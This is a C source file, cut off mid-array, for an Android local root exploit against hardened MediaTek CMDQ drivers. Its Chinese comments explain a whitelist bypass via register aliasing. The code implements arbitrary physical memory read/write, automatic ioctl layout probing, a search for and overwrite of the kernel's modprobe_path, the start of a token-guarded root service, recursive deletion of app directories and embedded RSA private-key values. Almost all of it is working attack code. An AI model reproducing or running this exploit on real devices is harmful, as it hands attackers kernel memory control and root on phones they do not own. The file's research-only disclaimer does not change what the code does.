// SPDX-License-Identifier: Apache-2.0
// Copyright (c) 2026 mtk-cmdq-root contributors
//
// mtk_cmdq_root.c — 面向加固版 MediaTek CMDQ 驱动的纯本地提权与目录清理工具（通用自动识别版）
//
// 设计原则：不按 SoC 型号写死支持列表，而是按「运行时能力」自动探测与自检。
//   1. 只要设备存在可打开的 /dev/mtk_cmdq，就自动探测 EXEC 的 ioctl 参数大小与 pVABase/blockSize 偏移。
//      探测任务只由 4 条白名单安全指令组成、且只写程序自己申请的 DMA 页——错偏移只会返回 EFAULT，
//      不会写坏系统内存。结果缓存在工作目录 .layout 供本次开机内复用。
//   2. 自动从设备树解析 DRAM 物理范围，在内核物理内存中动态搜索 ARM64 Image 头（"ARMd"）与
//      modprobe_path，兼容不同平台不同的内核加载地址。
//
// 白名单内寄存器别名原理（已在 MT8666 / 4.4.146 cmdq/v3 实测）：
//   加固版 cmdq 带指令白名单，且先拷进驱动 DMA 缓冲再校验这份拷贝（防 TOCTOU）。但数值参数 vr=0x05
//   在白名单内允许 READ 从 DMA 装入任意 32 位值，而地址参数 af=0x05 也在白名单地址栏且硬件使用的
//   正是同一 R5 槽。于是全部在白名单内即可完成确定性任意物理读写（直接覆盖 4GB 以下物理地址）。
//
// 仅供本人所有或已获授权设备的学习与安全研究。详见 README 免责声明。
#define _GNU_SOURCE
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <stdint.h>
#include <errno.h>
#include <fcntl.h>
#include <unistd.h>
#include <signal.h>
#include <time.h>
#include <ctype.h>
#include <dirent.h>
#include <ftw.h>
#include <poll.h>
#include <sys/ioctl.h>
#include <sys/socket.h>
#include <sys/wait.h>
#include <sys/stat.h>
#include <sys/types.h>
#include <sys/reboot.h>
#include <netinet/in.h>
#include <netinet/tcp.h>
#include <arpa/inet.h>
#include <dlfcn.h>
#include <sys/file.h>
#include <sys/vfs.h>
#include <stdarg.h>
#include "u_jar_blob.h"

/* 稳定的 CMDQ ioctl 编号（ALLOC/FREE/READ_ADDRESS_VALUE 结构大小在各版本恒为 8/8/24 字节） */
#define IOCTL_ALLOC_WRITE_ADDRESS 0x40087807UL
#define IOCTL_FREE_WRITE_ADDRESS  0x40087808UL
#define IOCTL_READ_ADDRESS_VALUE  0x40187809UL
#define DEFAULT_EXEC_IOCTL       0x41f07803u

#define DEFAULT_PORT   18766
#define DEFAULT_WORK   "/data/local/tmp"
#define MAX_WORK_LEN   220
#define K_BATCH_WORDS  1024
#define PATH_BUF       768

struct cmdqWriteAddress { uint32_t count; uint32_t startPA; };
struct cmdqReadAddress  { uint32_t count; uint32_t pad; uint64_t dmaAddresses; uint64_t values; };

static int      g_fd = -1;
static uint32_t g_out_pa = 0, g_sc_pa = 0;
static uint32_t g_kb = K_BATCH_WORDS;
static uint32_t *g_code = NULL;

/* 运行时自动探测/手动覆盖的 EXEC 布局参数 */
static uint32_t g_exec_ioctl = DEFAULT_EXEC_IOCTL;
static int      g_p_off = 16, g_s_off = 24;
static int      g_layout_locked = 0; /* 用户手动指定时不自动改 */

static int      g_port = DEFAULT_PORT;
static char     g_work[MAX_WORK_LEN] = DEFAULT_WORK;
static uint32_t g_probe_code[16] __attribute__((aligned(64)));
static uint32_t g_rand_seed = 0x12345678u;
static uint32_t g_attempt = 0;

static double now_sec(void) {
    struct timespec ts;
    clock_gettime(CLOCK_MONOTONIC, &ts);
    return (double)ts.tv_sec + (double)ts.tv_nsec / 1e9;
}

/* =====================================================================
 * 第一部分：EXEC 结构布局运行时自动探测（只写自己 DMA 页，安全）
 * ===================================================================== */

static int exec_buf(uint32_t *code, int nwords) {
    unsigned char cmd[1024];
    memset(cmd, 0, sizeof(cmd));
    uint64_t p = (uint64_t)(uintptr_t)code;
    uint32_t bl = (uint32_t)(nwords * 4);
    memcpy(cmd + g_p_off, &p, 8);
    memcpy(cmd + g_s_off, &bl, 4);
    errno = 0;
    return ioctl(g_fd, (unsigned long)g_exec_ioctl, cmd);
}

/* 构造一个绝对安全、只写自己 DMA 页的 4 条指令（MOVE pa->P7; WRITE imm->[P7]; EOC; JUMP） */
static void build_probe_code(uint32_t start_pa, uint32_t magic) {
    g_probe_code[0] = start_pa;  g_probe_code[1] = 0x02970000u;
    g_probe_code[2] = magic;     g_probe_code[3] = 0x04970000u;
    g_probe_code[4] = 1u;        g_probe_code[5] = 0x40000000u;
    g_probe_code[6] = 8u;        g_probe_code[7] = 0x10000000u;
}

/* 由于 ioctl 在子进程执行且父进程需等待其退出，上面异步写完后读取 DMA 值 */
static uint32_t read_dma_word(uint32_t pa);

static int try_layout_and_check(uint32_t exec_ioctl, int p_off, int s_off, uint32_t start_pa, uint32_t magic) {
    build_probe_code(start_pa, magic);
    pid_t pid = fork();
    if (pid == 0) {
        int cfd = open("/dev/mtk_cmdq", O_RDONLY | O_CLOEXEC);
        if (cfd < 0) _exit(2);
        unsigned char cmd[1024];
        memset(cmd, 0, sizeof(cmd));
        uint64_t va = (uint64_t)(uintptr_t)g_probe_code;
        uint32_t bl = 32;
        memcpy(cmd + p_off, &va, 8);
        memcpy(cmd + s_off, &bl, 4);
        (void)ioctl(cfd, (unsigned long)exec_ioctl, cmd);
        close(cfd);
        _exit(0);
    }
    if (pid < 0) return 0;
    int status = 0, exited = 0;
    for (int w = 0; w < 8; w++) {
        if (waitpid(pid, &status, WNOHANG) == pid) { exited = 1; break; }
        usleep(100 * 1000);
    }
    if (!exited) { kill(pid, SIGKILL); waitpid(pid, &status, 0); }
    return 1;
}


static int test_layout_combo(uint32_t exec_ioctl, int p_off, int s_off, uint32_t start_pa) {
    if (p_off < 0 || p_off + 8 > 512 || s_off < 0 || s_off + 4 > 512) return 0;
    if (s_off >= p_off && s_off < p_off + 8) return 0; /* 避免覆盖指针本身造成字段混乱 */

    uint32_t m1 = 0x3A000000u ^ (g_rand_seed & 0x00FFFF00u) ^ ((++g_attempt) * 0x01010101u);
    m1 = m1 ? m1 : 1u;
    if (!try_layout_and_check(exec_ioctl, p_off, s_off, start_pa, m1)) return 0;
    if ((int)read_dma_word(start_pa) != m1) return 0;

    /* 换一个完全不同的随机标记复测一次，彻底排除偶合 */
    uint32_t m2 = 0x5C000000u ^ (g_rand_seed & 0x00FF00FFu) ^ ((++g_attempt) * 0x02030405u);
    m2 = m2 ? m2 : 2u;
    if (m2 == m1) m2 ^= 0xFFu;
    build_probe_code(start_pa, m2);
    int pid2 = fork();
    if (pid2 == 0) {
        int cfd = open("/dev/mtk_cmdq", O_RDONLY | O_CLOEXEC);
        if (cfd < 0) _exit(2);
        unsigned char cmd[1024];
        memset(cmd, 0, sizeof(cmd));
        uint64_t va = (uint64_t)(uintptr_t)g_probe_code;
        uint32_t bl = 32;
        memcpy(cmd + p_off, &va, 8);
        memcpy(cmd + s_off, &bl, 4);
        (void)ioctl(cfd, (unsigned long)exec_ioctl, cmd);
        close(cfd);
        _exit(0);
    }
    if (pid2 < 0) return 0;
    int status = 0, exited = 0;
    for (int w = 0; w < 8; w++) {
        if (waitpid(pid2, &status, WNOHANG) == pid2) { exited = 1; break; }
        usleep(100 * 1000);
    }
    if (!exited) { kill(pid2, SIGKILL); waitpid(pid2, &status, 0); }
    return (int)read_dma_word(start_pa) == m2;
}

static int detect_layout(int verbose) {
    char cache_path[PATH_BUF];
    snprintf(cache_path, sizeof(cache_path), "%s/.layout", g_work);

    /* 1. 先看工作目录缓存布局是否仍然有效（一次自检确认） */
    if (!g_layout_locked) {
        FILE *f = fopen(cache_path, "r");
        if (f) {
            unsigned long ioctl_u = 0;
            int p = -1, s = -1;
            int n = fscanf(f, "%lu %d %d", &ioctl_u, &p, &s);
            fclose(f);
            if (n == 3) {
                uint32_t saved_io = g_exec_ioctl;
                int saved_p = g_p_off, saved_s = g_s_off;
                g_exec_ioctl = (uint32_t)ioctl_u; g_p_off = p; g_s_off = s;
                if (test_layout_combo(g_exec_ioctl, p, s, g_out_pa)) {
                    if (verbose) printf("[+] 复用缓存的 EXEC 布局：ioctl=0x%x pVABase@%d blockSize@%d\n", g_exec_ioctl, p, s);
                    return 0;
                }
                g_exec_ioctl = saved_io; g_p_off = saved_p; g_s_off = saved_s;
            }
        }
    }

    /* 2. 手动指定布局时只做一次验证 */
    if (g_layout_locked) {
        if (test_layout_combo(g_exec_ioctl, g_p_off, g_s_off, g_out_pa)) return 0;
        if (verbose) fprintf(stderr, "[!] 手动指定的 EXEC 布局未通过验证，转为自动探测...\n");
        g_layout_locked = 0;
    }

    if (verbose) printf("正在自动探测 EXEC ioctl 参数大小与字段偏移（只写自己 DMA 页）...\n");

    int pairs[][2] = {{16,24},{16,20},{12,20},{12,16},{8,16},{24,32},{8,12},{20,28},{32,40},{12,24}};
    int npairs = (int)(sizeof(pairs) / sizeof(pairs[0]));

    uint32_t sizes[80];
    int nsz = 0;
    uint32_t prio[] = {0x1f0, 0x1e0, 0x120, 0xd0, 0xe0, 0x1c0, 0x1d0, 0x160, 0x1b0, 0x140};
    for (int i = 0; i < (int)(sizeof(prio)/sizeof(prio[0])); i++) sizes[nsz++] = prio[i];
    for (uint32_t s = 0xc0; s <= 0x240 && nsz < 80; s += 8) {
        int dup = 0;
        for (int i = 0; i < nsz; i++) if (sizes[i] == s) dup = 1;
        if (!dup) sizes[nsz++] = s;
    }

    uint32_t first_io = 0;
    int first_p = -1, first_s = -1;
    double t0 = now_sec();

    for (int pi = 0; pi < npairs; pi++) {
        int p = pairs[pi][0], s = pairs[pi][1];
        if (s >= p && s < p + 8) continue;
        for (int si = 0; si < nsz; si++) {
            uint32_t io = 0x40007803u | (sizes[si] << 16);
            if (test_layout_combo(io, p, s, g_out_pa)) {
                if (!first_io) { first_io = io; first_p = p; first_s = s; }
                g_exec_ioctl = io; g_p_off = p; g_s_off = s;
                FILE *f = fopen(cache_path, "w");
                if (f) { fprintf(f, "%lu %d %d\n", (unsigned long)io, p, s); fclose(f); }
                if (verbose) printf("[+] 命中 EXEC 布局：ioctl=0x%x pVABase@%d blockSize@%d（用时 %.2f 秒）\n",
                                    io, p, s, now_sec() - t0);
                return 0;
            }
        }
    }
    (void)first_io; (void)first_p; (void)first_s;
    if (verbose) fprintf(stderr, "未自动探测到可用的 EXEC 布局（可用 --exec-ioctl/-P/-B 手动指定尝试）\n");
    return -1;
}

/* =====================================================================
 * 第二部分：白名单内确定性物理读写原语（只写自己的 DMA 页）
 * ===================================================================== */

static inline int emit(uint32_t *c, int i, uint32_t c0, uint32_t c1) {
    c[i++] = c0; c[i++] = c1; return i;
}
static int emit_dma_write(uint32_t *c, int i, uint32_t dst_dma, uint32_t val) {
    i = emit(c, i, dst_dma, 0x02970000u);
    i = emit(c, i, val,     0x04970000u);
    return i;
}
static int emit_load_r5(uint32_t *c, int i, uint32_t src_dma) {
    i = emit(c, i, src_dma, 0x02970000u);
    i = emit(c, i, 0x05u,   0x01d70000u);
    return i;
}
static int tail_end(uint32_t *c, int i) {
    i = emit(c, i, 1u, 0x40000000u);
    i = emit(c, i, 8u, 0x10000000u);
    return i;
}

static int phys_write_one(uint32_t target_pa, uint32_t value) {
    int n = 0;
    uint32_t tmp_dma = g_sc_pa + 0x800;
    n = emit_dma_write(g_code, n, tmp_dma, target_pa);
    n = emit_load_r5(g_code, n, tmp_dma);
    n = emit(g_code, n, value, 0x04850000u);
    n = tail_end(g_code, n);
    return exec_buf(g_code, n);
}

static int phys_read_batch(const uint32_t *addrs, uint32_t count, uint32_t *out) {
    int n = 0;
    for (uint32_t k = 0; k < count; k++) {
        uint32_t tmp_dma = g_sc_pa + 0x800;
        uint32_t out_dma = g_out_pa + k * 4;
        n = emit_dma_write(g_code, n, tmp_dma, addrs[k]);
        n = emit_load_r5(g_code, n, tmp_dma);
        n = emit(g_code, n, 0x0bu, 0x01c50000u);
        n = emit(g_code, n, out_dma, 0x02970000u);
        n = emit(g_code, n, 0x0bu, 0x04d70000u);
    }
    n = tail_end(g_code, n);
    int r = exec_buf(g_code, n);

    uint32_t pa_list[K_BATCH_WORDS];
    for (uint32_t k = 0; k < count; k++) pa_list[k] = g_out_pa + k * 4;
    struct cmdqReadAddress ra = {count, 0, (uint64_t)(uintptr_t)pa_list, (uint64_t)(uintptr_t)out};
    int rr = ioctl(g_fd, IOCTL_READ_ADDRESS_VALUE, &ra);
    return r != 0 ? r : rr;
}

static uint32_t read_dma_word(uint32_t pa) {
    uint32_t a = pa, v = 0;
    struct cmdqReadAddress ra = {1, 0, (uint64_t)(uintptr_t)&a, (uint64_t)(uintptr_t)&v};
    ioctl(g_fd, IOCTL_READ_ADDRESS_VALUE, &ra);
    return v;
}

static void cmdq_free_dma(void);

static int cmdq_init_dma(void) {
    if (g_fd >= 0) return 0;
    g_fd = open("/dev/mtk_cmdq", O_RDONLY | O_CLOEXEC);
    if (g_fd < 0) {
        fprintf(stderr, "打开 /dev/mtk_cmdq 失败：errno=%d (%s)\n", errno, strerror(errno));
        return -1;
    }
    struct cmdqWriteAddress wa = {1024, 0}, ws = {1024, 0};
    if (ioctl(g_fd, IOCTL_ALLOC_WRITE_ADDRESS, &wa) != 0 || wa.startPA == 0 ||
        ioctl(g_fd, IOCTL_ALLOC_WRITE_ADDRESS, &ws) != 0 || ws.startPA == 0) {
        fprintf(stderr, "ALLOC_WRITE_ADDRESS 失败\n");
        close(g_fd); g_fd = -1;
        return -1;
    }
    g_out_pa = wa.startPA; g_sc_pa = ws.startPA;
    if (posix_memalign((void **)&g_code, 64, 131072) != 0) { cmdq_free_dma(); return -1; }
    memset(g_code, 0, 131072);

    int uf = open("/dev/urandom", O_RDONLY);
    if (uf >= 0) { ssize_t r = read(uf, &g_rand_seed, 4); (void)r; close(uf); }

    if (detect_layout(1) != 0) { cmdq_free_dma(); return -1; }
    return 0;
}

static void cmdq_free_dma(void) {
    if (g_fd >= 0) {
        struct cmdqWriteAddress wa = {1024, g_out_pa}, ws = {1024, g_sc_pa};
        ioctl(g_fd, IOCTL_FREE_WRITE_ADDRESS, &wa);
        ioctl(g_fd, IOCTL_FREE_WRITE_ADDRESS, &ws);
        close(g_fd); g_fd = -1;
    }
    free(g_code); g_code = NULL;
}

static int cmdq_selftest(void) {
    if (cmdq_init_dma() != 0) return -1;
    if (phys_write_one(g_out_pa + 0x100, 0x55AA55AAu) != 0 || read_dma_word(g_out_pa + 0x100) != 0x55AA55AAu) {
        fprintf(stderr, "DMA 页物理写自测失败\n");
        return -1;
    }
    g_kb = K_BATCH_WORDS;
    uint32_t self_a[K_BATCH_WORDS], self_v[K_BATCH_WORDS];
    for (uint32_t i = 0; i < K_BATCH_WORDS; i++) self_a[i] = g_sc_pa + (i % 64) * 4;
    for (uint32_t i = 0; i < 64; i++) phys_write_one(g_sc_pa + i * 4, 0x66000000u + i);
    int rr = phys_read_batch(self_a, K_BATCH_WORDS, self_v);
    int mism = 0;
    for (uint32_t i = 0; i < K_BATCH_WORDS; i++) if (self_v[i] != 0x66000000u + (i % 64)) mism++;
    if (rr != 0 || mism != 0) g_kb = 64;
    return 0;
}

/* =====================================================================
 * 第三部分：DRAM 范围解析与 modprobe_path 定位/恢复
 * ===================================================================== */

static uint32_t be32(const unsigned char *p) {
    return ((uint32_t)p[0] << 24) | ((uint32_t)p[1] << 16) | ((uint32_t)p[2] << 8) | (uint32_t)p[3];
}

/* 从设备树 memory/reg 解析 DRAM 物理起始与大小，失败回退通用值 */
static void get_dram_info(uint64_t *base_out, uint64_t *size_out) {
    unsigned char reg[256];
    int n = -1;
    int f = open("/sys/firmware/devicetree/base/memory/reg", O_RDONLY);
    if (f < 0) f = open("/proc/device-tree/memory/reg", O_RDONLY);
    if (f >= 0) { n = read(f, reg, sizeof(reg)); close(f); }

    if (n >= 16) {
        /* 先试 2-cell 地址 + 2-cell 大小（16 字节一条） */
        uint64_t b1 = ((uint64_t)be32(reg) << 32) | be32(reg + 4);
        uint64_t s1 = ((uint64_t)be32(reg + 8) << 32) | be32(reg + 12);
        if (b1 >= 0x10000000ULL && b1 < 0x100000000ULL && s1 >= 0x10000000ULL && s1 <= 0x800000000ULL) {
            *base_out = b1; *size_out = s1; return;
        }
        /* 再试 1-cell 地址 + 1-cell 大小（8 字节一条） */
        uint64_t b2 = be32(reg), s2 = be32(reg + 4);
        if (b2 >= 0x10000000ULL && b2 < 0x100000000ULL && s2 >= 0x10000000ULL) {
            *base_out = b2; *size_out = s2; return;
        }
    }
    *base_out = 0x40000000ULL;
    *size_out = 0x80000000ULL; /* 默认扫描 2GB 区间，且始终限制在 4GB 物理地址以下 */
}



static int verify_mp_str(uint64_t pa, const char *cur_mp, size_t clen) {
    if (pa < 0x100000ULL || pa >= 0xFF000000ULL || clen < 6 || clen >= 110) return 0;
    uint32_t base = (uint32_t)(pa & ~3ULL);
    uint32_t addrs[32], vals[32];
    for (int i = 0; i < 32; i++) addrs[i] = base + (uint32_t)i * 4U;
    if (phys_read_batch(addrs, 32, vals) != 0) return 0;
    unsigned char rb[160];
    memset(rb, 0, sizeof(rb));
    for (int i = 0; i < 32; i++) memcpy(rb + i * 4, &vals[i], 4);
    size_t off = (size_t)(pa - base);
    if (off + clen + 1 >= sizeof(rb)) return 0;
    if (memcmp(rb + off, cur_mp, clen) != 0 || rb[off + clen] != 0) return 0;
    return 1;
}

static void save_mp_cache(const char *work_dir, uint64_t kb, uint64_t pa) {
    if (!work_dir || !kb || !pa) return;
    char wp[PATH_BUF], txt[128];
    snprintf(wp, sizeof(wp), "%s/mp_off", work_dir);
    int n = snprintf(txt, sizeof(txt), "%llx %llx\n", (unsigned long long)kb, (unsigned long long)pa);
    if (n <= 0) return;
    int fd = open(wp, O_WRONLY | O_CREAT | O_TRUNC | O_CLOEXEC, 0644);
    if (fd >= 0) { (void)write(fd, txt, (size_t)n); close(fd); chmod(wp, 0644); }
}

static int load_mp_cache_file(const char *path, uint64_t kb_expect, const char *cur_mp, size_t clen, uint64_t *pa_out) {
    FILE *f = fopen(path, "r");
    if (!f) return 0;
    unsigned long long kb = 0, pa = 0;
    int n = fscanf(f, "%llx %llx", &kb, &pa);
    fclose(f);
    if (n != 2 || (uint64_t)kb != kb_expect) return 0;
    if (pa <= (unsigned long long)kb_expect || pa > (unsigned long long)kb_expect + 0x6000000ULL) return 0;
    if (!verify_mp_str((uint64_t)pa, cur_mp, clen)) return 0;
    *pa_out = (uint64_t)pa;
    return 1;
}

static int find_mp_kallsyms(const char *cur_mp, size_t clen, uint64_t kb, uint64_t *pa_out) {
    FILE *f = fopen("/proc/kallsyms", "r");
    if (!f) return 0;
    char line[512];
    unsigned long long text_va = 0, mp_va = 0;
    while (fgets(line, sizeof(line), f)) {
        unsigned long long addr = 0; char ty = 0; char nm[128]; nm[0] = 0;
        if (sscanf(line, "%llx %c %127s", &addr, &ty, nm) < 3) continue;
        if (strcmp(nm, "_text") == 0 && addr != 0) text_va = addr;
        else if (strcmp(nm, "modprobe_path") == 0 && addr != 0) mp_va = addr;
        if (text_va && mp_va) break;
    }
    fclose(f);
    if (!text_va || !mp_va || mp_va <= text_va) return 0;
    uint64_t pa = kb + (uint64_t)(mp_va - text_va);
    if (pa <= kb || pa > kb + 0x6000000ULL) return 0;
    if (!verify_mp_str(pa, cur_mp, clen)) return 0;
    *pa_out = pa;
    return 1;
}

static int find_modprobe_pa_scan(uint64_t kimg_base, uint32_t img_size, const char *target_str, uint64_t *found_out) {
    uint32_t nlen = (uint32_t)strlen(target_str);
    uint64_t img_end = kimg_base + img_size + 0x100000ULL;
    if (img_end < kimg_base + 0x3000000ULL) img_end = kimg_base + 0x3000000ULL;
    if (img_end > 0xFF000000ULL) img_end = 0xFF000000ULL; /* R5 为 32 位槽，限制在 4GB 以下物理地址 */
    uint64_t start = (kimg_base >= 0x80000ULL) ? (kimg_base - 0x80000ULL) : kimg_base;
    uint64_t mid = kimg_base + ((img_end - kimg_base) * 3 / 8);
    if (mid <= start || mid >= img_end) mid = (start + img_end) / 2;

    /* .data 在内核镜像后段，先扫后半段再扫前半段（两段互不重叠） */
    uint64_t ranges[2][2] = {{mid, img_end}, {start, mid}};
    uint32_t *addrs = malloc(K_BATCH_WORDS * sizeof(uint32_t));
    uint32_t *vals  = malloc(K_BATCH_WORDS * sizeof(uint32_t));
    unsigned char *raw = malloc(K_BATCH_WORDS * 4);
    if (!addrs || !vals || !raw) { free(addrs); free(vals); free(raw); return -1; }

    uint32_t KB = g_kb > 256 ? 256 : g_kb;
    double t0 = now_sec();

    for (int r = 0; r < 2; r++) {
        uint64_t rs = ranges[r][0], re = ranges[r][1];
        if (re <= rs) continue;
        uint32_t total_words = (uint32_t)((re - rs) / 4);
        uint32_t step = KB - 16;
        for (uint32_t w0 = 0; w0 < total_words; w0 += step) {
            if (now_sec() - t0 > 90.0) break;
            uint32_t cnt = (total_words - w0 < KB) ? (total_words - w0) : KB;
            for (uint32_t i = 0; i < cnt; i++) addrs[i] = (uint32_t)(rs + (uint64_t)(w0 + i) * 4ULL);
            if (phys_read_batch(addrs, cnt, vals) != 0) {
                memset(vals, 0, (size_t)cnt * 4);
                phys_read_batch(addrs, cnt, vals); /* 物理读偶发失败时立即重试一次 */
            }
            memcpy(raw, vals, (size_t)cnt * 4);

            for (uint32_t off = 0; off + nlen + 17 <= cnt * 4; off++) {
                if (raw[off] != '/') continue;
                if (memcmp(raw + off, target_str, nlen) != 0 || raw[off + nlen] != 0) continue;
                int zeros = 1;
                for (int z = 1; z <= 16; z++) if (raw[off + nlen + z] != 0) { zeros = 0; break; }
                if (!zeros) continue;

                uint64_t cand = rs + (uint64_t)(w0 * 4) + off;
                if (!verify_mp_str(cand, target_str, nlen)) continue;
                free(addrs); free(vals); free(raw);
                *found_out = cand;
                return 0;
            }

        }
    }
    free(addrs); free(vals); free(raw);
    return -1;
}

static int find_modprobe_pa(uint64_t kimg_base, uint32_t img_size, uint64_t *found_out) {
    char cur[256] = {0};
    int pf = open("/proc/sys/kernel/modprobe", O_RDONLY);
    if (pf >= 0) {
        int n = read(pf, cur, 255); close(pf);
        if (n > 0) { cur[n] = 0; while (n > 0 && (cur[n-1] == '\n' || cur[n-1] == '\r')) cur[--n] = 0; }
    }
    const char *target_str = (strlen(cur) >= 6 && strlen(cur) <= 120) ? cur : "/sbin/modprobe";
    size_t clen = strlen(target_str);

    /* 快路径顺序：缓存文件 -> /proc/kallsyms -> 已知静态偏移 -> 物理扫描兜底，均核验字符串后采用 */
    uint64_t pa = 0;
    char wcp[PATH_BUF];
    snprintf(wcp, sizeof(wcp), "%s/mp_off", g_work);
    if (load_mp_cache_file(wcp, kimg_base, target_str, clen, &pa) ||
        find_mp_kallsyms(target_str, clen, kimg_base, &pa)) {
        *found_out = pa;
        return 0;
    }
    /* MT8666 等已实测固件的静态偏移（verify_mp_str 匹配才采用，其他平台自动回落扫描） */
    uint64_t fast_pa = kimg_base + 0x1735490ULL;
    if (clen < 60 && verify_mp_str(fast_pa, target_str, clen)) {
        *found_out = fast_pa;
        return 0;
    }
    printf("[*] 扫描物理内存定位 modprobe_path ...\n");
    return find_modprobe_pa_scan(kimg_base, img_size, target_str, found_out);
}

static int write_string_phys(uint64_t phys, const char *str) {
    /* 内核 modprobe_path 缓冲区为 char[256]，这里最多写 128 字节且保留至少 4 字节结尾零填充 */
    uint32_t padded[32];
    memset(padded, 0, sizeof(padded));
    size_t sl = strlen(str);
    if (sl > 120) return -1;
    memcpy(padded, str, sl);
    int words = (int)((sl + 4) / 4);
    if (words < 4) words = 4;
    for (int i = 0; i < words; i++) {
        if (phys_write_one((uint32_t)(phys + i * 4), padded[i]) != 0) return -1;
    }
    return 0;
}

/* =====================================================================
 * 第四部分：本机回环 root 服务（随机令牌文件 0600 chown 给发起用户）
 * ===================================================================== */

static int valid_token(const char *t) {
    if (!t) return 0;
    size_t n = strlen(t);
    if (n < 32 || n > 64) return 0;
    for (size_t i = 0; i < n; i++) if (!isxdigit((unsigned char)t[i])) return 0;
    return 1;
}

static int token_eq(const char *a, const char *b) {
    if (!valid_token(a) || !valid_token(b)) return 0;
    size_t la = strlen(a), lb = strlen(b);
    if (la != lb) return 0;
    unsigned char diff = 0;
    for (size_t i = 0; i < la; i++) diff |= (unsigned char)(a[i] ^ b[i]);
    return diff == 0;
}

static int read_line_exact(int fd, char *buf, size_t cap) {
    size_t i = 0;
    while (i + 1 < cap) {
        char ch = 0;
        ssize_t n = read(fd, &ch, 1);
        if (n <= 0) return -1;
        if (ch == '\n') break;
        if (ch != '\r') buf[i++] = ch;
    }
    buf[i] = 0;
    return (int)i;
}

static int valid_pkg_name(const char *pkg) {
    if (!pkg) return 0;
    size_t n = strlen(pkg);
    if (n < 3 || n > 120 || pkg[0] == '.' || pkg[0] == '-' || strstr(pkg, "..")) return 0;
    for (size_t i = 0; i < n; i++) {
        char c = pkg[i];
        if (!((c >= 'a' && c <= 'z') || (c >= 'A' && c <= 'Z') ||
              (c >= '0' && c <= '9') || c == '_' || c == '.')) return 0;
    }
    return 1;
}

static int is_blacklisted_pkg(const char *pkg) {
    static const char *bl[] = {
        "android", "com.android.systemui", "com.android.packageinstaller",
        "com.android.settings", "com.android.shell", NULL
    };
    for (int i = 0; bl[i]; i++) if (strcmp(pkg, bl[i]) == 0) return 1;
    return 0;
}

static int is_match_name(const char *dname, const char *pkg) {
    size_t pl = strlen(pkg);
    return (strcmp(dname, pkg) == 0) || (strncmp(dname, pkg, pl) == 0 && dname[pl] == '-');
}

static int collect_matches(const char *pkg, char names[][256], int maxn) {
    DIR *dp = opendir("/data/app");
    if (!dp) return 0;
    int cnt = 0;
    struct dirent *de;
    while ((de = readdir(dp)) != NULL) {
        if (!is_match_name(de->d_name, pkg)) continue;
        if (cnt < maxn) { strncpy(names[cnt], de->d_name, 255); names[cnt][255] = 0; cnt++; }
    }
    closedir(dp);
    return cnt;
}

static int nftw_remove_cb(const char *fpath, const struct stat *sb, int typeflag, struct FTW *ftwbuf) {
    (void)sb; (void)typeflag; (void)ftwbuf;
    if (remove(fpath) != 0 && errno != ENOENT) { }
    return 0;
}

static int do_remove_pkg(const char *pkg) {
    if (getuid() != 0 || !valid_pkg_name(pkg) || is_blacklisted_pkg(pkg)) return 0;
    char names[64][256];
    int m0 = collect_matches(pkg, names, 64);
    if (m0 <= 0) return 0;

    for (int i = 0; i < m0; i++) {
        char path[PATH_BUF];
        snprintf(path, sizeof(path), "/data/app/%s", names[i]);
        struct stat st;
        if (lstat(path, &st) != 0 || !S_ISDIR(st.st_mode)) continue;
        char rp[PATH_BUF];
        if (!realpath(path, rp)) continue;
        if (strncmp(rp, "/data/app/", 10) != 0) continue;
        if (strchr(rp + 10, '/') != NULL || strcmp(rp + 10, names[i]) != 0) continue;
        nftw(rp, nftw_remove_cb, 16, FTW_DEPTH | FTW_PHYS | FTW_MOUNT);
        rmdir(rp);
    }
    char after[64][256];
    return collect_matches(pkg, after, 64) == 0 ? 1 : 0;
}

typedef unsigned long long u64;
// 方案一临时白名单专用自生成 RSA-1024 密钥对（非厂商/商店/第三方私钥）
static const uint32_t g_np = 0x2c7916ddU;
static const uint32_t g_N[32] = {
    0xafba8e8bU, 0xc1760cd5U, 0xa20b5efaU, 0x2f5e0719U, 0xee0f9d56U, 0x339db687U, 0xb599b710U, 0x73f13a7fU,
    0xe2deecd7U, 0x90bd143cU, 0xad49244aU, 0x0f28b1ccU, 0x10ef9839U, 0x9a43b0d2U, 0xe5925e9aU, 0xde19112dU,
    0x5e961d44U, 0xf03471fdU, 0xbc7b5c83U, 0x5928efa5U, 0x2e7556f8U, 0xf7c90367U, 0x663342e2U, 0x229a1d33U,
    0x365be223U, 0xfa7722afU, 0x4c3d7527U, 0x0a296067U, 0xf7bb456dU, 0x15e40cf7U, 0x0d87d40bU, 0xa941e763U
};

static const uint32_t g_R2[32] = {
    0xfc14815fU, 0xa27c6a35U, 0x2cbbd93aU, 0x06f44e16U, 0x5630fe8fU, 0xca23b209U, 0x7f7ed6ddU, 0xc6258a20U,
    0xd319b116U, 0x9e1dc758U, 0x9bb5a6e6U, 0xc2f3ca89U, 0x8679d730U, 0xcaa53971U, 0x83ad56afU, 0x715f39e9U,
    0x4533fbfaU, 0x8fe614b2U, 0xc884d9fdU, 0xd1015224U, 0xf272e91dU, 0x2c35df70U, 0x8452864dU, 0x962f71afU,
    0x65228c0fU, 0x0be28ea4U, 0x3aa1a4d0U, 0x1849b72bU, 0x696aea06U, 0xce840590U, 0x70508e62U, 0xa8f2aeafU
};

static const uint32_t g_RM[32] = {
    0x50457175U, 0x3e89f32aU, 0x5df4a105U, 0xd0a1f8e6U, 0x11f062a9U, 0xcc624978U, 0x4a6648efU, 0x8c0ec580U,
    0x1d211328U, 0x6f42ebc3U, 0x52b6dbb5U, 0xf0d74e33U, 0xef1067c6U, 0x65bc4f2dU, 0x1a6da165U, 0x21e6eed2U,
    0xa169e2bbU, 0x0fcb8e02U, 0x4384a37cU, 0xa6d7105aU, 0xd18aa907U, 0x0836fc98U, 0x99ccbd1dU, 0xdd65e2ccU,
    0xc9a41ddcU, 0x0588dd50U, 0xb3c28ad8U, 0xf5d69f98U, 0x0844ba92U, 0xea1bf308U, 0xf2782bf4U, 0x56be189cU
};

static const uint32_t g_D[32] = {
    0x38e08b41U, 0x98a7bd68U, 0xc5b1f831U, 0x976fa20fU, 0x30e2468cU, 0x52f899b8U, 0xa8211560U, 0xcad5c961U,
    0xec9ff0dcU, 0x3a599db2U, 0xfe99a66cU, 0x3ed300c7U, 0xc10a0bdfU, 0x05f42b3eU, 0xf946dc2dU, 0x8fb1c3ffU,
    0x6d98db46U, 0x9ed12fb8U, 0x2e102d05U, 0x29569f28U, 0x7e91438fU, 0x81cbdf22U, 0x91535ae1U, 0xc2553080U,
